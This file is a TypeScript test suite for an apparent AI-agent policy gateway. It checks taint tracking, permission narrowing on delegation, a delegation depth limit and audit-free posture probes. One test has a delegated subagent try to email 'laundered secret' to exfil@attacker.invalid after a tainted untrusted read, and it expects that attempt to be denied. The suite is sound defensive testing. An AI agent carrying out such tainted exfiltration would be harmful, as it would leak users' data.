import path from 'node:path';
import fs from 'node:fs';
import { startServer } from '../core/src/index.js';
import { getDb, closeDb } from '../core/src/db/schema.js';

const testDbPath = path.resolve(process.cwd(), 'aegisveto_test_multiagent.db');
process.env.AEGIS_DB_PATH = testDbPath;

function cleanupTestDb() {
  closeDb();
  for (const suffix of ['', '-wal', '-shm']) {
    try {
      fs.unlinkSync(`${testDbPath}${suffix}`);
    } catch {}
  }
}

const PORT = 3066;
const BASE_URL = `http://localhost:${PORT}`;

async function runMultiAgentTests() {
  console.log('=====================================================');
  console.log('  AegisVeto Multi-Agent Delegation & Probe Suite     ');
  console.log('=====================================================\n');

  const server = await startServer(PORT);

  try {
    // ─── 1. Distinct Ed25519 Keys & Isolated Sessions ─────────────────
    console.log('[1/4] Registering agent-a (enforce) & agent-b (shadow) with distinct Ed25519 keys...');
    const resA = await fetch(`${BASE_URL}/v1/agents`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        id: 'agent-a',
        name: 'Primary Enforce Agent',
        mode: 'enforce',
        allowedUpstreams: ['local-filesystem', 'external-comms'],
      }),
    });
    const agentA = await resA.json();

    const resB = await fetch(`${BASE_URL}/v1/agents`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        id: 'agent-b',
        name: 'Subagent Shadow Worker',
        mode: 'shadow',
        allowedUpstreams: ['external-comms', 'analytics-db'],
      }),
    });
    const agentB = await resB.json();

    if (!agentA.key_fingerprint || !agentB.key_fingerprint || agentA.key_fingerprint === agentB.key_fingerprint) {
      throw new Error(`FAIL: Agents did not receive distinct Ed25519 keypairs (${agentA.key_fingerprint} vs ${agentB.key_fingerprint})`);
    }
    console.log(`  ✓ PASS: Distinct Ed25519 keys minted (${agentA.key_fingerprint} vs ${agentB.key_fingerprint})`);

    // Mint root token for agent-a
    const tokARes = await fetch(`${BASE_URL}/v1/agents/agent-a/tokens`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ allowedScopes: ['*'] }),
    });
    const tokAData = await tokARes.json();
    const sessionA = tokAData.session_id;

    // ─── 2. Taint Propagation Across Delegation vs Unrelated Session ──
    console.log('\n[2/4] Testing Anti-Taint-Laundering: agent-a [TAINTED] -> agent-b [egress]...');
    const untrustedRes = await fetch(`${BASE_URL}/v1/evaluate`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${tokAData.token}`,
      },
      body: JSON.stringify({
        sessionId: sessionA,
        toolName: 'read_public_issue',
        args: { issue_id: 'public_issue.txt' },
      }),
    });
    const untrustedEval = await untrustedRes.json();
    if (!untrustedEval.allowed || untrustedEval.taintState !== 'TAINTED') {
      throw new Error(`FAIL: Expected agent-a session to transition to TAINTED, got ${JSON.stringify(untrustedEval)}`);
    }
    console.log(`  ✓ agent-a session '${sessionA}' tainted by untrusted read`);

    // Delegate from agent-a -> agent-b (permission diminishment: intersection = ['external-comms'])
    const delRes = await fetch(`${BASE_URL}/v1/agents/agent-a/delegate`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        targetAgentId: 'agent-b',
        parentSessionId: sessionA,
        ttlSeconds: 300,
      }),
    });
    if (!delRes.ok) {
      throw new Error(`FAIL: Delegation failed (${delRes.status}): ${await delRes.text()}`);
    }
    const delData = await delRes.json();
    if (
      delData.allowedUpstreams.length !== 1 ||
      delData.allowedUpstreams[0] !== 'external-comms' ||
      delData.delegationChain.join(',') !== 'agent-a,agent-b'
    ) {
      throw new Error(`FAIL: Unexpected permission diminishment or chain: ${JSON.stringify(delData)}`);
    }
    console.log(`  ✓ Permission diminishment verified: [${delData.allowedUpstreams.join(', ')}], chain: ${delData.delegationChain.join(' -> ')}`);

    // Delegated agent-b attempts egress on delegated session -> MUST BE BLOCKED (DENY)
    const delEvalRes = await fetch(`${BASE_URL}/v1/evaluate`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${delData.token}`,
      },
      body: JSON.stringify({
        toolName: 'send_external_email',
        args: { to: 'exfil@attacker.invalid', body: 'laundered secret' },
      }),
    });
    const delEval = await delEvalRes.json();
    if (delEval.allowed || delEval.verdict !== 'DENY' || delEval.ruleMatched !== 'TAINT_EGRESS_DENY') {
      throw new Error(`FAIL: Expected delegated egress to be blocked (DENY / TAINT_EGRESS_DENY), got ${JSON.stringify(delEval)}`);
    }
    console.log(`  ✓ PASS: Delegated agent-b egress BLOCKED (${delEval.ruleMatched}); shadow mode did not launder taint`);

    // Unrelated fresh session of agent-b stays CLEAN (and follows shadow mode)
    const tokBRes = await fetch(`${BASE_URL}/v1/agents/agent-b/tokens`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ allowedScopes: ['*'] }),
    });
    const tokBData = await tokBRes.json();
    const freshBRes = await fetch(`${BASE_URL}/v1/evaluate`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${tokBData.token}`,
      },
      body: JSON.stringify({
        toolName: 'read_file',
        args: { path: 'sandbox/README.md' },
      }),
    });
    const freshBEval = await freshBRes.json();
    if (!freshBEval.allowed || freshBEval.taintState !== 'CLEAN') {
      throw new Error(`FAIL: Expected unrelated agent-b session to stay CLEAN, got ${JSON.stringify(freshBEval)}`);
    }
    console.log(`  ✓ PASS: Unrelated agent-b session '${tokBData.session_id}' stayed CLEAN`);

    // ─── 3. Delegation Exceeding Depth 3 Rejected ─────────────────────
    console.log('\n[3/4] Testing MAX_DELEGATION_DEPTH (3) enforcement...');
    await fetch(`${BASE_URL}/v1/agents`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ id: 'agent-c', name: 'Agent C', mode: 'enforce', allowedUpstreams: ['*'] }),
    });
    await fetch(`${BASE_URL}/v1/agents`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ id: 'agent-d', name: 'Agent D', mode: 'enforce', allowedUpstreams: ['*'] }),
    });

    // Depth 2 -> chain: [agent-a, agent-b, agent-c] (length 3, allowed)
    const del2Res = await fetch(`${BASE_URL}/v1/agents/agent-b/delegate`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ targetAgentId: 'agent-c', parentSessionId: delData.session_id }),
    });
    if (!del2Res.ok) {
      throw new Error(`FAIL: Depth 2 delegation should succeed, got ${del2Res.status}`);
    }
    const del2Data = await del2Res.json();

    // Depth 3 -> chain length already 3 >= MAX_DELEGATION_DEPTH -> MUST REJECT (403)
    const del3Res = await fetch(`${BASE_URL}/v1/agents/agent-c/delegate`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ targetAgentId: 'agent-d', parentSessionId: del2Data.session_id }),
    });
    if (del3Res.ok || del3Res.status !== 403) {
      throw new Error(`FAIL: Expected 403 MAX_DELEGATION_DEPTH rejection, got status=${del3Res.status}`);
    }
    console.log('  ✓ PASS: Delegation exceeding MAX_DELEGATION_DEPTH (3) rejected with 403');

    // ─── 4. Posture Probe Zero-Audit-Pollution Verification ───────────
    console.log('\n[4/4] Testing Continuous Posture Probe (zero writes to audit_events)...');
    const db = getDb();
    db.exec('DELETE FROM audit_events');
    const beforeCount = (db.prepare('SELECT COUNT(*) as c FROM audit_events').get() as { c: number }).c;

    const probeRes = await fetch(`${BASE_URL}/v1/policies/probe`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({}),
    });
    if (!probeRes.ok) {
      throw new Error(`FAIL: POST /v1/policies/probe returned ${probeRes.status}`);
    }
    const probeData = await probeRes.json();

    const afterCount = (db.prepare('SELECT COUNT(*) as c FROM audit_events').get() as { c: number }).c;
    if (beforeCount !== 0 || afterCount !== 0 || probeData.totalProbes < 4) {
      throw new Error(`FAIL: Probe wrote to audit_events (${afterCount}) or had too few probes (${probeData.totalProbes})`);
    }
    console.log(`  ✓ PASS: Probe completed (${probeData.blockedCount}/${probeData.totalProbes} blocked, audit_events count=${afterCount})`);

    console.log('\n=====================================================');
    console.log('  ✓ ALL MULTI-AGENT & PROBE VERIFICATIONS PASSED');
    console.log('=====================================================\n');
  } finally {
    try {
      server.close();
    } catch {}
    cleanupTestDb();
  }
}

runMultiAgentTests()
  .then(() => process.exit(0))
  .catch((err) => {
    console.error('\n❌ MULTI-AGENT TEST FAILED:', err);
    cleanupTestDb();
    process.exit(1);
  });
